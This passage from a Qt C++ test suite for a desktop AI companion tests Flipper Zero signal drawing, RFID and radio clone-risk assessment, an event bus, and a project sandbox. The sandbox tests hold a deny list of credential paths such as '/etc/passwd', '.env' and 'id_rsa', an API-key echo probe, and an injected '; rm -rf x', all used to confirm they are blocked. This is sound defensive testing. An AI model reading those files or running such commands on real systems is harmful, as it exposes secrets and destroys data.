        const QJsonObject nec = Scope::infraredFrame("NEC", 0x04, 0x08);
        const QJsonArray pulses = nec.value("pulses").toArray();
        QCOMPARE(pulses.size(), 2 + 64 + 1);
        QCOMPARE(pulses[0].toArray(), QJsonArray({1, 9000.0}));
        QCOMPARE(pulses[1].toArray(), QJsonArray({0, 4500.0}));
        // Address 0x04 is 00100000 sent low bit first: the third space is long.
        QCOMPARE(pulses[3].toArray()[1].toDouble(), 560.0);
        QCOMPARE(pulses[7].toArray()[1].toDouble(), 1690.0);
        const QJsonArray parts = nec.value("segments").toArray();
        QCOMPARE(parts.size(), 6);
        QCOMPARE(parts[2].toObject().value("label").toString(), QString("address inverted"));
        QVERIFY(parts[2].toObject().value("marked").toBool() && !parts[1].toObject().value("marked").toBool());
        // Every NEC frame is the same length: a byte and its inverse always
        // hold eight ones between them.
        QCOMPARE(nec.value("total").toDouble(), Scope::infraredFrame("nec", 0xFF, 0x00).value("total").toDouble());
        QCOMPARE(nec.value("total").toDouble(), 9000 + 4500 + 32 * 560 + 16 * 560 + 16 * 1690 + 560.0);
        QCOMPARE(Scope::infraredFrame("SIRC", 0x01, 0x15).value("pulses").toArray().size(), 2 + 24);
        QVERIFY(Scope::infraredFrame("RC6", 1, 2).isEmpty());

        // EM4100: 64 bits of two halves each, and a 1 followed by a 1 never
        // joins into a longer pulse, because every bit flips in its middle.
        const QJsonObject tag = Scope::em4100Frame(QByteArray::fromHex("1A00C0FFEE"));
        QCOMPARE(tag.value("total").toDouble(), 64 * 512.0);
        QCOMPARE(tag.value("shortest").toDouble(), 256.0);
        for (const auto &pulse : tag.value("pulses").toArray())
            QVERIFY(pulse.toArray()[1].toDouble() <= 512.0);
        QCOMPARE(tag.value("segments").toArray().size(), 1 + 20 + 2);
        QCOMPARE(tag.value("segments").toArray()[1].toObject().value("label").toString(), QString("1"));
        QVERIFY(Scope::em4100Frame(QByteArray::fromHex("1A00")).isEmpty());

        // Through the library: the card is drawn from the capture, a capture
        // with nothing to draw says so, and a signal card needs a capture.
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        const int rfid = backend.captures().add(Analysis::lfrfid("EM4100", QByteArray::fromHex("1A00C0FFEE")));
        const int other = backend.captures().add(Analysis::lfrfid("H10301", QByteArray::fromHex("0A1B2C")));
        const int radio = backend.captures().add(QJsonObject{
            {"kind", "subghz"},
            {"bands", QJsonArray{QJsonObject{{"frequency_mhz", 315.0}, {"packets", 0}},
                                 QJsonObject{{"frequency_mhz", 433.92}, {"packets", 4}}}}});
        const QVariantList cards = backend.resolveCards({
            QJsonObject{{"type", "signal"}, {"title", "Wave"}, {"capture_id", rfid}},
            QJsonObject{{"type", "signal"}, {"title", "Wave"}, {"capture_id", other}},
            QJsonObject{{"type", "signal"}, {"title", "Bands"}, {"capture_id", radio}}});
        QCOMPARE(cards[0].toMap().value("type").toString(), QString("signal"));
        QCOMPARE(cards[0].toMap().value("trace").toMap().value("kind").toString(), QString("pulses"));
        QVERIFY(cards[0].toMap().value("text").toString().contains("Manchester"));
        QCOMPARE(cards[1].toMap().value("type").toString(), QString("alert"));
        const QVariantList bars = cards[2].toMap().value("trace").toMap().value("bars").toList();
        QCOMPARE(bars.size(), 2);
        QCOMPARE(bars[1].toMap().value("label").toString(), QString("433.92 MHz"));
        QCOMPARE(bars[1].toMap().value("value").toDouble(), 1.0);
        QCOMPARE(bars[0].toMap().value("value").toDouble(), 0.0);

        QJsonObject found;
        backend.runTool("capture_get", {{"capture_id", rfid}}, [&found](const QJsonObject &result) { found = result; });
        QVERIFY(found.value("data").toObject().value("signal_card").toBool());
        QString error;
        QVERIFY(!Brain::validateRespond({{"mood", "happy"}, {"line", "hi"},
                                         {"cards", QJsonArray{QJsonObject{{"type", "signal"}, {"title", "Wave"}}}}}, &error));
        QVERIFY(error.contains("capture_id"));
    }

    void heReactsWhenTheFlipperComesAndGoes()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        auto *port = new FakePort;
        port->replies["help"] = "Commands:\r\nhelp\r\ninfo\r\nrfid";
        // Before he is settled in, a Flipper that was already there isn't news.
        backend.flipper().attach(port);
        QTRY_VERIFY(backend.flipperConnected());
        QCOMPARE(backend.line(), QString());
        backend.flipper().detach();
        QCOMPARE(backend.line(), QString());

        backend.setReactions(true);
        port = new FakePort;
        port->replies["help"] = "Commands:\r\nhelp\r\ninfo\r\nrfid";
        port->replies["info power"] = "charge_level : 12";
        QStringList said;
        connect(&backend, &Backend::lineChanged, this, [&] { said << backend.mood() + ": " + backend.line(); });
        backend.flipper().attach(port);
        // The hello, then the battery once it has been read. With the window
        // out of sight he doesn't chirp; the line is just there.
        QTRY_COMPARE(said.size(), 2);
        QCOMPARE(said[0], QString("idle: Ooh, my Flipper is here!"));
        QCOMPARE(said[1], QString("excited: My Flipper is down to 12%. Feed it!"));
        QCOMPARE(backend.mood(), QString("worried"));
        QCOMPARE(backend.revealed(), int(backend.line().size()));
        backend.flipper().detach();
        QCOMPARE(backend.line(), QString("Hey, where did my Flipper go?"));
        QCOMPARE(backend.mood(), QString("worried"));
    }

    static void appendEvent(const QString &path, const QByteArray &bytes)
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::Append));
        file.write(bytes);
    }

    static QByteArray eventLine(const QString &id, const QString &kind, const QString &level,
                                const QString &text, const QJsonObject &extra = {})
    {
        QJsonObject event{{"id", id}, {"t", double(QDateTime::currentMSecsSinceEpoch())}, {"source", "snappy.test"},
                          {"kind", kind}, {"level", level}, {"text", text}};
        for (auto it = extra.begin(); it != extra.end(); ++it)
            event[it.key()] = it.value();
        return QJsonDocument(event).toJson(QJsonDocument::Compact) + "\n";
    }

    void theEventBusFollowsItsFile()
    {
        QTemporaryDir dir;
        const QString path = dir.path() + "/events.jsonl";
        appendEvent(path, eventLine("old", "focus.started", "info", "before we started"));
        EventBus bus;
        QList<QJsonObject> got;
        connect(&bus, &EventBus::received, this, [&](const QJsonObject &event) { got << event; });
        bus.start(path);
        // What was there already is kept, not announced.
        QCOMPARE(bus.recent(10).size(), 1);
        QVERIFY(got.isEmpty());

        appendEvent(path, eventLine("a", "run.failed", "alert", "make failed", {{"say", "Uh oh."}}));
        appendEvent(path, "not json\n{\"id\":\"x\",\"t\":1,\"source\":\"BAD\",\"kind\":\"k\"}\n");
        // Half a line waits for the rest of it.
        const QByteArray half = eventLine("b", "run.passed", "loud", "make passed");
        appendEvent(path, half.left(20));
        bus.readNew();
        QCOMPARE(got.size(), 1);
        QCOMPARE(got[0].value("kind").toString(), QString("run.failed"));
        QCOMPARE(got[0].value("say").toString(), QString("Uh oh."));
        appendEvent(path, half.mid(20));
        bus.readNew();
        QCOMPARE(got.size(), 2);
        // An unknown level is taken as info.
        QCOMPARE(got[1].value("level").toString(), QString("info"));

        // His own posts land in the file and in recent(), but aren't news to him.
        QString error;
        QVERIFY2(bus.post("capture.saved", "Read em4100", "info", {{"capture_id", 3}}, &error), qPrintable(error));
        bus.readNew();
        QCOMPARE(got.size(), 2);
        QCOMPARE(bus.recent(1).at(0).toObject().value("source").toString(), QString("wexxy"));
        QVERIFY(!bus.post("Bad Kind", "x"));

        QCOMPARE(bus.recent(10, "run").size(), 2);
        QCOMPARE(bus.recent(10, "ru").size(), 0);
        QCOMPARE(bus.recent(1, "run").at(0).toObject().value("kind").toString(), QString("run.passed"));

        // Trimmed by someone else (a new file in its place): only what is
        // new in it is announced.
        QFile old(path);
        QVERIFY(old.open(QIODevice::ReadOnly));
        const QByteArray kept = old.readAll().split('\n').mid(2).join('\n');
        old.close();
        QFile replacement(path + ".tmp");
        QVERIFY(replacement.open(QIODevice::WriteOnly));
        replacement.write(kept + eventLine("c", "focus.ended", "notice", "done"));
        replacement.close();
        QVERIFY(QFile::remove(path));
        QVERIFY(QFile::rename(path + ".tmp", path));
        bus.readNew();
        QCOMPARE(got.size(), 3);
        QCOMPARE(got[2].value("id").toString(), QString("c"));
    }

    void theEventBusTrimsItself()
    {
        QTemporaryDir dir;
        const QString path = dir.path() + "/events.jsonl";
        EventBus bus;
        bus.start(path);
        const QByteArray filler = eventLine("f", "filler", "info", QString(250, 'x'));
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly));
        for (qint64 written = 0; written <= EventBus::MaxBytes; written += filler.size())
            file.write(filler);
        file.close();
        QVERIFY(bus.post("last.one", "the newest"));
        QVERIFY(QFileInfo(path).size() < EventBus::MaxBytes);
        QVERIFY(file.open(QIODevice::ReadOnly));
        const QList<QByteArray> lines = file.readAll().trimmed().split('\n');
        QCOMPARE(lines.size(), EventBus::KeepLines);
        QVERIFY(lines.last().contains("last.one"));
    }

    void heSpeaksUpForEventsOnTheBus()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        backend.setReactions(true);
        const QString path = backend.events().path();
        QCOMPARE(path, dir.path() + "/events.jsonl");

        appendEvent(path, eventLine("1", "build.done", "info", "quietly logged"));
        backend.events().readNew();
        QCOMPARE(backend.line(), QString());

        appendEvent(path, eventLine("2", "focus.started", "notice", "Focus: 45 minutes"));
        backend.events().readNew();
        QCOMPARE(backend.line(), QString("Focus: 45 minutes"));
        QCOMPARE(backend.mood(), QString("happy"));
        QCOMPARE(backend.revealed(), int(backend.line().size()));

        appendEvent(path, eventLine("3", "run.failed", "alert", "make failed with exit 2",
                                    {{"say", "Uh oh, make failed."}, {"mood", "worried"}}));
        backend.events().readNew();
        QCOMPARE(backend.line(), QString("Uh oh, make failed."));
        QCOMPARE(backend.mood(), QString("worried"));
        // An alert is said out loud with the window out of sight too.
        QCOMPARE(backend.revealed(), 0);
        // A mood he doesn't have falls back to one he does.
        appendEvent(path, eventLine("4", "ci.failed", "alert", "CI is red", {{"mood", "furious"}}));
        backend.events().readNew();
        // If the last line is still being chirped, this one follows it.
        QTRY_COMPARE_WITH_TIMEOUT(backend.line(), QString("CI is red"), 15000);
        QCOMPARE(backend.mood(), QString("worried"));

        QStringList names;
        for (const auto &tool : backend.tools())
            names << tool.toObject().value("name").toString();
        QVERIFY(names.contains("recent_events"));
        QJsonObject result;
        backend.runTool("recent_events", {{"kind", "run"}}, [&](const QJsonObject &r) { result = r; });
        const QJsonArray events = result.value("data").toObject().value("events").toArray();
        QCOMPARE(events.size(), 1);
        QCOMPARE(events[0].toObject().value("text").toString(), QString("make failed with exit 2"));
        QVERIFY(!events[0].toObject().contains("say"));
        QVERIFY(events[0].toObject().contains("time"));

        // The Flipper arriving goes on the bus for other plugins.
        auto *port = new FakePort;
        port->replies["help"] = "Commands:\r\nhelp\r\ninfo\r\nrfid";
        backend.flipper().attach(port);
        QTRY_COMPARE(backend.events().recent(1, "flipper").size(), 1);
        QCOMPARE(backend.events().recent(1, "flipper").at(0).toObject().value("kind").toString(),
                 QString("flipper.connected"));

        // Off: nothing said, no tool, nothing posted.
        QCOMPARE(backend.command({{"cmd", "events"}, {"text", "off"}}).value("events").toBool(), false);
        appendEvent(path, eventLine("5", "run.failed", "alert", "ignored"));
        backend.events().readNew();
        QVERIFY(backend.line() != QString("ignored"));
        names.clear();
        for (const auto &tool : backend.tools())
            names << tool.toObject().value("name").toString();
        QVERIFY(!names.contains("recent_events"));
        const int before = backend.events().recent(50).size();
        backend.flipper().detach();
        QCOMPARE(backend.events().recent(50).size(), before);
    }

    void conversationIsASwitch()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        QSignalSpy changes(&backend, &Backend::conversationChanged);
        QVERIFY(backend.conversation());
        QVERIFY(backend.command({{"cmd", "conversation"}, {"text", "off"}}).value("ok").toBool());
        QVERIFY(!backend.conversation());
        QCOMPARE(backend.state().value("conversation").toBool(), false);
        QVERIFY(!backend.command({{"cmd", "conversation"}, {"text", "maybe"}}).value("ok").toBool());
        backend.toggleConversation();
        QCOMPARE(changes.size(), 2);
        // Nothing is being recorded, so there is nothing to draw or count down.
        QCOMPARE(backend.state().value("levels").toArray().size(), 0);
        QCOMPARE(backend.state().value("send_in").toDouble(), -1.0);
        QCOMPARE(backend.state().value("hands_free").toBool(), false);
    }

    void theProjectFolderIsFencedIn()
    {
        QTemporaryDir dir, outside;
        write(dir.path() + "/main.py", "import os\n\ndef greet(name):\n    return 'hi ' + name\n\nprint(greet('you'))\n");
        QDir(dir.path()).mkpath("src/deep");
        write(dir.path() + "/src/deep/notes.txt", "greet is defined in main.py\n");
        write(dir.path() + "/.env", "API_KEY=do-not-read\n");
        write(dir.path() + "/.env.example", "API_KEY=\n");
        write(outside.path() + "/secret.txt", "not yours\n");
        QVERIFY(QFile::link(outside.path() + "/secret.txt", dir.path() + "/way-out.txt"));

        // Until the user names a folder there is nothing to see and no tools.
        Project project(false);
        QVERIFY(project.tools().isEmpty());
        QJsonObject result;
        const auto call = [&](const QString &name, const QJsonObject &input) {
            result = {};
            project.call(name, input, [&result](const QJsonObject &reply) { result = reply; });
            return result.value("data").toObject();
        };
        call("project_read", {{"path", "main.py"}});
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("not_supported"));

        // A whole home folder is not a project; one folder in it is.
        QString error;
        QVERIFY(!project.setRoot(QDir::homePath(), &error));
        QVERIFY(!project.setRoot(dir.path() + "/nowhere", &error));
        QVERIFY(project.setRoot(dir.path(), &error));

        QVERIFY(Project::pathAllowed("src/main.cpp") && Project::pathAllowed(".env.example"));
        for (const QString bad : {"../x", "/etc/passwd", ".git/config", "a/.git/hooks/x", ".env", "conf/.env.local",
                                  "keys/server.pem", "id_rsa", "id_ed25519.pub", ""})
            QVERIFY2(!Project::pathAllowed(bad), qPrintable(bad));
        QVERIFY(project.resolve("way-out.txt", &error).isEmpty());
        QVERIFY(error.contains("outside"));
        QCOMPARE(project.resolve("src/new/file.txt", &error), dir.path() + "/src/new/file.txt");

        // Listing, reading and searching stay inside, and skip the secrets.
        QStringList files;
        for (const auto &file : call("project_files", {}).value("files").toArray())
            files << file.toString();
        QVERIFY(files.contains("main.py") && files.contains("src/deep/notes.txt") && files.contains(".env.example"));
        QVERIFY(!files.contains(".env"));
        QCOMPARE(call("project_read", {{"path", "main.py"}, {"from_line", 3}, {"lines", 2}}).value("text").toString(),
                 QString("3\tdef greet(name):\n4\t    return 'hi ' + name\n"));
        QVERIFY(result.value("data").toObject().value("more").toBool());
        call("project_read", {{"path", ".env"}});
        QVERIFY(!result.value("ok").toBool());
        call("project_read", {{"path", "way-out.txt"}});
        QVERIFY(!result.value("ok").toBool());
        const QJsonArray matches = call("project_search", {{"pattern", "greet|API_KEY"}}).value("matches").toArray();
        QStringList found;
        for (const auto &match : matches)
            found << match.toObject().value("path").toString();
        QVERIFY(found.contains("main.py") && found.contains("src/deep/notes.txt"));
        QVERIFY(!found.contains(".env"));

        // Only the exact commands the user listed run, in the project, and
        // without Wexxy's own environment.
        call("project_run", {{"command", "echo hi"}});
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("not_allowed"));
        qputenv("ANTHROPIC_API_KEY", "secret-for-the-test");
        const QString command = "pwd; echo \"[$ANTHROPIC_API_KEY]\"; exit 3";
        QVERIFY(project.allowCommand(command, &error));
        result = {};
        project.call("project_run", {{"command", command}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        qunsetenv("ANTHROPIC_API_KEY");
        QCOMPARE(result.value("output").toString(), QFileInfo(dir.path()).canonicalFilePath() + "\n[]\n");
        QCOMPARE(result.value("exit_code").toInt(), 3);
        call("project_run", {{"command", command + "; rm -rf x"}});
        QVERIFY(!result.value("ok").toBool());
        // A new folder starts with no commands.
        QVERIFY(project.setRoot(outside.path(), &error));
        QVERIFY(project.commands().isEmpty());
    }

    void editsAreDiffedAndAskedAbout()
    {
        const QVariantList rows = Project::diff("a\nb\nc\nd\ne\nf\ng\n", "a\nb\nc\nD\ne\nf\ng\nh\n", 1);
        QStringList lines;
        for (const auto &row : rows)
            lines << row.toStringList().join("|");
        QCOMPARE(lines, QStringList({" |c|3", "-|d|4", "+|D|4", " |e|5", "…||", " |g|7", "+|h|8"}));
        QVERIFY(Project::diff("same\n", "same\n").isEmpty());
        QCOMPARE(Project::diff("", "new\nfile", 2).size(), 2);

        QTemporaryDir dir, data;
        write(dir.path() + "/main.py", "def greet(name):\n    return 'hi ' + name\n");
        Backend backend(data.path(), false);
        QVERIFY(backend.command({{"cmd", "project"}, {"text", dir.path()}}).value("ok").toBool());
        QVERIFY(backend.projectLine().contains(dir.path()));
        const QJsonObject edit{{"path", "main.py"}, {"old_text", "'hi '"}, {"new_text", "'hello '"}};

        // Text that isn't there, or is there twice, is refused before anyone is asked.
        QJsonObject result;
        const auto run = [&](const QJsonObject &input) {
            result = {};
            backend.runTool("project_edit", input, [&result](const QJsonObject &reply) { result = reply; });
        };
        run({{"path", "main.py"}, {"old_text", "nope"}, {"new_text", "x"}});
        QVERIFY(result.value("error").toObject().value("message").toString().contains("isn't in the file"));
        run({{"path", "main.py"}, {"old_text", "e"}, {"new_text", "x"}});
        QVERIFY(result.value("error").toObject().value("message").toString().contains("times"));
        run({{"path", ".env"}, {"old_text", ""}, {"new_text", "X=1"}});
        QVERIFY(!result.value("ok").toBool() && backend.confirmText().isEmpty());

        // Asked with the diff, and refused: the file is as it was.
        run(edit);
        QVERIFY(result.isEmpty());
        QCOMPARE(backend.confirmText(), QString("Change main.py?"));
        QCOMPARE(backend.confirmDiff().size(), 3);
        QCOMPARE(backend.confirmDiff()[1].toStringList(), QStringList({"-", "    return 'hi ' + name", "2"}));
        backend.answerConfirm("no");
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("denied"));
        QVERIFY(backend.confirmDiff().isEmpty());

        // "Always" is only a yes here: the next change is asked about too.
        run(edit);
        backend.answerConfirm("always");
        QVERIFY(result.value("ok").toBool());
        QFile file(dir.path() + "/main.py");
        QVERIFY(file.open(QIODevice::ReadOnly));
        QCOMPARE(file.readAll(), QByteArray("def greet(name):\n    return 'hello ' + name\n"));
        QVERIFY(backend.trusted().isEmpty());
        run({{"path", "docs/new.md"}, {"old_text", ""}, {"new_text", "# New\n"}});
        QCOMPARE(backend.confirmText(), QString("Create docs/new.md?"));
        // One question at a time.
        const QJsonObject second{{"path", "main.py"}, {"old_text", "'hello '"}, {"new_text", "'hey '"}};
        run(second);
        QCOMPARE(result.value("error").toObject().value("code").toString(), QString("busy"));
        backend.answerConfirm("yes");
        QVERIFY(QFile::exists(dir.path() + "/docs/new.md"));
        // A file that changes while the question is open isn't overwritten.
        run(second);
        write(dir.path() + "/main.py", "someone else was here\n");
        backend.answerConfirm("yes");
        QVERIFY(result.value("error").toObject().value("message").toString().contains("changed while"));
        QFile changed(dir.path() + "/main.py");
        QVERIFY(changed.open(QIODevice::ReadOnly));
        QCOMPARE(changed.readAll(), QByteArray("someone else was here\n"));

        // What he changed is shown with the reply, whatever he says about it.
        backend.show({{"mood", "proud"}, {"line", "Done."}});
        QCOMPARE(backend.cards().size(), 3);
        QCOMPARE(backend.cards()[0].toMap().value("type").toString(), QString("diff"));
        QCOMPARE(backend.cards()[0].toMap().value("title").toString(), QString("main.py"));
        QCOMPARE(backend.cards()[1].toMap().value("title").toString(), QString("docs/new.md"));
        QCOMPARE(backend.cards()[2].toMap().value("title").toString(), QString("Commands he ran"));
    }

    void terminalsAreFoundAndLookedInto()
    {
        const auto client = [](const QString &address, const QString &app, int history) {
            return QJsonObject{{"address", address}, {"class", app}, {"focusHistoryID", history}, {"mapped", true}, {"pid", 100}};
        };
        const QJsonArray clients{client("0xa1", "wexxy", 0), client("0xb2", "foot", 2), client("0xc3", "Alacritty", 1),
                                 client("0xd4", "chromium", 3)};
        // With no window named it is the terminal used last, not whatever has focus.
        QCOMPARE(Terminal::pick(clients, {}).value("address").toString(), QString("0xc3"));
        QCOMPARE(Terminal::pick(clients, "0xb2").value("address").toString(), QString("0xb2"));
        QVERIFY(Terminal::pick(clients, "0xff").isEmpty());
        QVERIFY(Terminal::pick({client("0xd4", "chromium", 0)}, {}).isEmpty());

        // A terminal (100) with a shell (200) running make (300) in a project.
        QTemporaryDir proc;
        const auto process = [&proc](int pid, const QString &name, int parent, int tty, int foreground,
                                     const QByteArray &commandLine, const QString &cwd) {
            QDir().mkpath(QString("%1/%2").arg(proc.path()).arg(pid));
            write(QString("%1/%2/stat").arg(proc.path()).arg(pid),
                  QString("%1 (%2) S %3 %1 %1 %4 %5 4194304 0 0").arg(pid).arg(name).arg(parent).arg(tty).arg(foreground).toUtf8());
            write(QString("%1/%2/cmdline").arg(proc.path()).arg(pid), commandLine);
            QFile::link(cwd, QString("%1/%2/cwd").arg(proc.path()).arg(pid));
        };
        process(100, "foot", 1, 0, -1, QByteArray("foot\0", 5), "/home/me");
        process(200, "bash", 100, 34816, 300, QByteArray("bash\0", 5), "/home/me/code");
        process(300, "make (odd) name", 200, 34816, 300, QByteArray("make\0-j8\0test\0", 14), "/home/me/code/app");
        const QJsonObject running = Terminal::inspect(100, proc.path());
        QCOMPARE(running.value("command").toString(), QString("make -j8 test"));
        QCOMPARE(running.value("cwd").toString(), QString("/home/me/code/app"));
        QCOMPARE(running.value("at_prompt").toBool(), false);
        QCOMPARE(running.value("tmux").toBool(), false);
        // Two shells under one process (a terminal server): no telling which is meant.
        process(201, "bash", 100, 34817, 201, QByteArray("bash\0", 5), "/home/me");
        QVERIFY(Terminal::inspect(100, proc.path()).isEmpty());
    }

    void capturesAreAssessedAndCompared()
    {
        const QJsonObject tag = Analysis::lfrfid("EM4100", QByteArray::fromHex("1A00C0FFEE"));
        QCOMPARE(Analysis::assess(tag).value("level").toString(), QString("high"));
        QCOMPARE(Analysis::assess(tag).value("security").toString(), QString("none"));
        const auto card = [](const QString &protocol) {
            return Analysis::assess({{"kind", "nfc"}, {"protocol", protocol}}).value("level").toString();
        };
        QCOMPARE(card("Mifare Classic"), QString("high"));
        QCOMPARE(card("NTAG215"), QString("high"));
        QCOMPARE(card("Mifare DESFire"), QString("low"));
        QCOMPARE(card("ISO14443-4A"), QString("unknown"));
        const auto radio = [](const QString &heard) {
            return Analysis::assess({{"kind", "subghz"}, {"bands", QJsonArray{QJsonObject{{"heard", heard}}}}});
        };
        QCOMPARE(radio("Princeton 24bit\r\nKey:0x00A1B2C3").value("level").toString(), QString("high"));
        QCOMPARE(radio("KeeLoq 64bit\r\nKey:0x1122334455667788").value("level").toString(), QString("low"));
        QCOMPARE(radio("CAME Atomo 62bit").value("level").toString(), QString("low"));
        QCOMPARE(radio("CAME 12bit").value("level").toString(), QString("high"));
        QVERIFY(radio("Oregon2 weather station").isEmpty());
        QVERIFY(Analysis::assess({{"kind", "file"}}).isEmpty());

        // One bit apart.
        const QJsonObject other = Analysis::lfrfid("EM4100", QByteArray::fromHex("1A00C0FFEF"));
        const QJsonObject compared = Analysis::compare(tag, other);
        QCOMPARE(compared.value("bits_total").toInt(), 40);
        QCOMPARE(compared.value("bits_differing").toInt(), 1);
        QCOMPARE(compared.value("identical").toBool(), false);
        QCOMPARE(Analysis::compare(tag, tag).value("identical").toBool(), true);
        QCOMPARE(Analysis::compare(tag, tag).value("bits_differing").toInt(), 0);
        // Two presses of a rolling remote carry different keys.
        const QJsonObject press = Analysis::compare(
            {{"kind", "subghz"}, {"bands", QJsonArray{QJsonObject{{"frequency_mhz", 433.92}, {"packets", 1}, {"heard", "KeeLoq 64bit\r\nKey:0x1122334455667788"}}}}},
            {{"kind", "subghz"}, {"bands", QJsonArray{QJsonObject{{"frequency_mhz", 433.92}, {"packets", 1}, {"heard", "KeeLoq 64bit\r\nKey:0x99AA334455667788"}}}}});
        QCOMPARE(press.value("rows").toArray().last().toArray()[0].toString(), QString("keys at 433.92 MHz"));
        QCOMPARE(press.value("differs").toArray().last().toBool(), true);

        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        const int one = backend.captures().add(tag), two = backend.captures().add(other);
        const QVariantList cards = backend.resolveCards({
            QJsonObject{{"type", "compare"}, {"title", "Same?"}, {"capture_id", one}, {"other_id", two}},
            QJsonObject{{"type", "compare"}, {"title", "Same?"}, {"capture_id", one}}});
        const QVariantList rows = cards[0].toMap().value("rows").toList();
        const QVariantList marks = cards[0].toMap().value("marks").toList();
        QCOMPARE(rows.size(), marks.size());
        QCOMPARE(rows[0].toStringList(), QStringList({"", QString("Capture %1").arg(one), QString("Capture %1").arg(two)}));
        QCOMPARE(rows.last().toStringList(), QStringList({"bits that differ", "1 of 40", ""}));
        QVERIFY(marks.last().toBool() && !marks[1].toBool());
        QCOMPARE(cards[1].toMap().value("type").toString(), QString("alert"));
        QJsonObject result;
        backend.runTool("capture_compare", {{"capture_id", one}, {"other_id", two}}, [&result](const QJsonObject &r) { result = r; });
        QCOMPARE(result.value("data").toObject().value("bits_differing").toInt(), 1);
    }

    void rawInfraredKeepsItsTimings()
    {
        const QString output = "ir rx raw\r\nReceiving RAW INFRARED...\r\nRAW, 6 samples:\r\n9000 4500 560 560 560 1690 \r\n";
        const QJsonObject facts = Analysis::parseIrReceive(output);
        QCOMPARE(facts.value("protocol").toString(), QString("RAW"));
        QCOMPARE(facts.value("samples").toArray().size(), 6);
        // Half a line of timings isn't a signal yet.
        QVERIFY(Analysis::parseIrReceive("RAW, 6 samples:\r\n9000 4500 56").isEmpty());

        // The card is drawn from what was recorded: a mark first, by turns.
        const QJsonObject trace = Scope::trace(facts);
        QVERIFY(trace.value("recorded").toBool());
        QCOMPARE(trace.value("total").toDouble(), 16870.0);
        QCOMPARE(trace.value("pulses").toArray()[0].toArray(), QJsonArray({1, 9000.0}));
        QCOMPARE(trace.value("pulses").toArray()[5].toArray(), QJsonArray({0, 1690.0}));

        // The same press twice lands within a few percent; a different one doesn't.
        QJsonObject again = facts, different = facts;
        again["samples"] = QJsonArray{9040, 4480, 570, 550, 565, 1700};
        different["samples"] = QJsonArray{9040, 4480, 570, 1690, 565, 560};
        QCOMPARE(Analysis::compare(facts, again).value("same_timing").toBool(), true);
        QCOMPARE(Analysis::compare(facts, again).value("identical").toBool(), true);
        QCOMPARE(Analysis::compare(facts, different).value("same_timing").toBool(), false);

        // Asked for raw, the Flipper is asked for raw.
        Flipper flipper(false);
        auto *port = new FakePort;
        port->replies["help"] = "help info rfid ir";
        port->replies["ir rx raw"] = "Receiving RAW INFRARED...\r\nRAW, 6 samples:\r\n9000 4500 560 560 560 1690 \r\n";
        port->streaming << "ir rx raw";
        flipper.attach(port);
        QTRY_VERIFY(flipper.connected());
        QTRY_VERIFY(!flipper.busy());
        QJsonObject result;
        flipper.call("ir_receive", {{"raw", true}}, [&result](const QJsonObject &reply) { result = reply; });
        QTRY_VERIFY(!result.isEmpty());
        QCOMPARE(result.value("data").toObject().value("samples").toArray().size(), 6);
    }

    void reportsTakeTheirEvidenceFromTheLibrary()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        const int id = backend.captures().add(Analysis::lfrfid("EM4100", QByteArray::fromHex("1A00C0FFEE")));
        QJsonObject result;
        backend.runTool("write_report", {
            {"title", "Front door | review"},
            {"summary", "One fob was read."},
            {"findings", QJsonArray{
                QJsonObject{{"title", "Fob can be copied"}, {"severity", "high"}, {"capture_id", id},
                            {"detail", "The fob answers any reader."}, {"recommendation", "Replace the readers."}},
                QJsonObject{{"title", "Missing"}, {"severity", "urgent"}, {"capture_id", 999}, {"detail", "Nothing."}}}}},
            [&result](const QJsonObject &reply) { result = reply; });
        QVERIFY(result.value("ok").toBool());
        const QString path = result.value("data").toObject().value("path").toString();
        QVERIFY(path.startsWith(dir.path() + "/reports/") && path.endsWith("-front-door-review.md"));
        QFile file(path);
        QVERIFY(file.open(QIODevice::ReadOnly));
        const QString text = QString::fromUtf8(file.readAll());
        QVERIFY(text.startsWith("# Front door | review\n"));
        QVERIFY(text.contains("### 1. Fob can be copied (high)"));
        // The evidence line and the note on the technology are the library's and the app's.
        QVERIFY(text.contains(QString("**Evidence:** capture %1").arg(id)));
        QVERIFY(text.contains("EM4100 tag, card ID 12648430"));
        QVERIFY(text.contains("**About this technology:** 125 kHz proximity tags"));
        QVERIFY(text.contains("### 2. Missing (info)"));
        QVERIFY(text.contains("capture 999 is not in the library"));
        QVERIFY(text.contains(QString("| %1 | ").arg(id)));
        backend.runTool("write_report", {{"title", ""}, {"summary", "x"}}, [&result](const QJsonObject &reply) { result = reply; });
        QVERIFY(!result.value("ok").toBool());
    }

    void watchingAnnouncesEachTagOnce()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        // No Flipper, nothing to watch with.
        QVERIFY(!backend.command({{"cmd", "watch"}, {"text", "on"}}).value("ok").toBool());

        auto *port = new FakePort;
        port->replies["help"] = "help info rfid";
        port->replies["rfid read"] = "Reading RFID...\r\nPress Ctrl+C to abort\r\nEM4100 1A00C0FFEE\r\n";
        port->streaming << "rfid read";
        backend.flipper().attach(port);
        QTRY_VERIFY(backend.flipper().connected());
        QTRY_VERIFY(!backend.flipper().busy());
        backend.flipper().setMirror(false);

        QVERIFY(backend.command({{"cmd", "watch"}, {"text", "on"}}).value("ok").toBool());
        QVERIFY(backend.watching() && backend.state().value("watching").toBool());
        QTRY_COMPARE(backend.line(), QString("Ooh, a new one! EM4100 tag, card ID 12648430"));
        QCOMPARE(backend.cards().size(), 3);
        QCOMPARE(backend.cards()[0].toMap().value("rows").toList()[1].toStringList()[1], QString("none"));
        QCOMPARE(backend.cards()[2].toMap().value("type").toString(), QString("signal"));
        QCOMPARE(backend.captures().search("").size(), 1);

        // It is read again while it lies there, and not announced or kept again.
        QTRY_VERIFY_WITH_TIMEOUT(port->written.count("rfid read") >= 2, 8000);
        QTRY_VERIFY(!backend.flipper().busy());
        QCOMPARE(backend.captures().search("").size(), 1);

        // Off stops the read that is waiting.
        port->replies["rfid read"] = "Reading RFID...\r\nPress Ctrl+C to abort\r\n";
